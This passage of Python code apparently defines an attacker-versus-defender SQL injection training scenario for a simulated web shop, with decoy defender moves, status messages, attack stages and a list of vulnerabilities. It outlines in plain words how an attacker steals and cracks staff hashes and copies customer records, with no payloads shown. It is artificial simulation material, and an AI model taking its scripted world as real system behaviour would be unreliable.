        output="Certificate Name: shop01\n  Expiry Date: VALID: 61 days",
        summary="The certificate is fine.",
        lesson="HTTPS protects data on its way to the site. It carries an injection just as safely as any other request.",
        typed=("certbot", "openssl x509|s_client"),
        seconds=30,
        prompt=ADMIN,
    ),
    decoy(
        id="back_up_database",
        side="defender",
        title="Back up the database",
        command="sudo mysqldump shop -r /srv/backups/shop.sql",
        output="",
        summary="There is a fresh backup. The attacker can still read the original.",
        lesson="A backup helps when data is lost or changed. It does nothing against someone who copies it.",
        typed=("mysqldump|mariadb-dump *",),
        seconds=300,
        prompt=ADMIN,
    ),
)


def situation(w: ShopWorld, side: Side) -> list[str]:
    if side == "defender":
        found = [
            ("inject" in w.seen, "Someone has been sending database commands through the search box."),
            ("staff" in w.seen, "The staff or customer table was read."),
            ("admin" in w.seen, "An outsider has used the admin page."),
            (not w.query_unsafe, "The search query is fixed."),
            (w.filter_on, "The web filter is on."),
            (not w.errors_shown, "Database errors are hidden."),
            (w.database_account_limited, "The website can read only products."),
            (not w.weak_hashes, "Staff passwords are new."),
            (not w.admin_open, "Only the office can open the admin page."),
            (w.records_encrypted, "The customer records are encrypted."),
        ]
        return w.defender_address_facts() + [text for yes, text in found if yes]
    found = [
        (w.form_found and not w.query_fixed, "The search box runs database commands."),
        (w.query_fixed, "The search box is fixed. Injection no longer works."),
        (w.filtered and not w.disguised, "A web filter refuses your usual requests."),
        (w.tables_known, "The database has the tables customers, orders, products and staff."),
        (w.access_denied, "The website's database account can no longer read the tables you want."),
        (w.has_hash and w.password is None and not w.crack_failed, f"You have {STAFF}'s password hash in staff.hash."),
        (w.password is not None, f"You cracked {STAFF}'s password: {w.password}."),
        (w.crack_failed, "The staff password is stored with a slow hash and cannot be cracked."),
        (w.password_refused, "That password no longer works."),
        (w.signed_in, "You signed in to the admin page. Your cookie is in the file jar."),
        (w.admin_refused, "The admin page refuses addresses outside the office."),
        (w.copied > 0, f"You have {w.copied:.0%} of the customer records."),
        (w.records_unreadable, "The customer records are encrypted."),
    ]
    return w.attacker_address_facts() + [text for yes, text in found if yes]


def new_world(rng: random.Random) -> ShopWorld:
    return ShopWorld(addresses=pick_addresses(rng, (1, 2, 3)), lists_needed=rng.choice((1, 2, 3, 3)))


SCENARIO = Scenario(
    id="sql-injection",
    name="SQL injection",
    summary=(
        "An attacker finds a search box that passes text straight to the shop's database, "
        "steals a staff login and goes after the customer records."
    ),
    attacker_goal="Copy the customer records from the shop's database.",
    defender_goal="Notice the attack, find how they get in, fix it and keep the customer records safe.",
    attacker_brief=(
        f"Your target is a small web shop at {SITE}. It has a public search page at /search?q= and "
        "a staff page at /admin/login. You want the customers table."
    ),
    defender_brief=(
        "You look after shop01, a web shop with a MySQL database called shop. Visitors use the search page. "
        f"Staff manage orders at /admin from the office network, {OFFICE}. The website reads the database as the user "
        "shopweb. The site's code is in /srv/shop, and the developers keep tested fixes there as branches. "
        "The branch for the search page is fix/prepared-search. Maintenance scripts are in /srv/shop/bin."
    ),
    situation=situation,
    evidence=lambda w: set(w.seen) | ({"probe"} if w.seen else set()),
    asset="Customer records",
    defender_prompt=ADMIN,
    cleanup_turns=8,
    stages=(
        Stage("probe", "Test"),
        Stage("inject", "Inject"),
        Stage("staff", "Read logins"),
        Stage("crack", "Crack"),
        Stage("admin", "Sign in"),
        Stage("steal", "Steal data"),
    ),
    vulnerabilities=(
        Vulnerability(
            "shown_errors",
            "Errors shown to visitors",
            "The site prints database errors on the page, including the query.",
            lambda w: w.errors_shown,
        ),
        Vulnerability(
            "unsafe_query",
            "Unsafe search query",
            "The search box builds its database query from whatever a visitor types.",
            lambda w: w.query_unsafe,
        ),
        Vulnerability(
            "wide_account",
            "Database account with too many rights",
            "The website can read every table, although it needs only one.",
            lambda w: not w.database_account_limited,
        ),
        Vulnerability(
            "weak_hash",
            "Weak password storage",
            "Staff passwords are stored as MD5, which is fast to crack.",
            lambda w: w.weak_hashes,
        ),
        Vulnerability(
            "open_admin",
            "Admin page open to everyone",
            "Any address can reach the staff login, and a password is enough.",
            lambda w: w.admin_open,
        ),
        Vulnerability(
            "plain_records",
            "Unencrypted customer records",
            "Anyone who can read the table can read the details in it.",
            lambda w: not w.records_encrypted,
        ),
    ),
    moves=ATTACKER_MOVES + DEFENDER_MOVES + DECOYS,
    new_world=new_world,
    attacker_has_way_in=attacker_has_way_in,
)
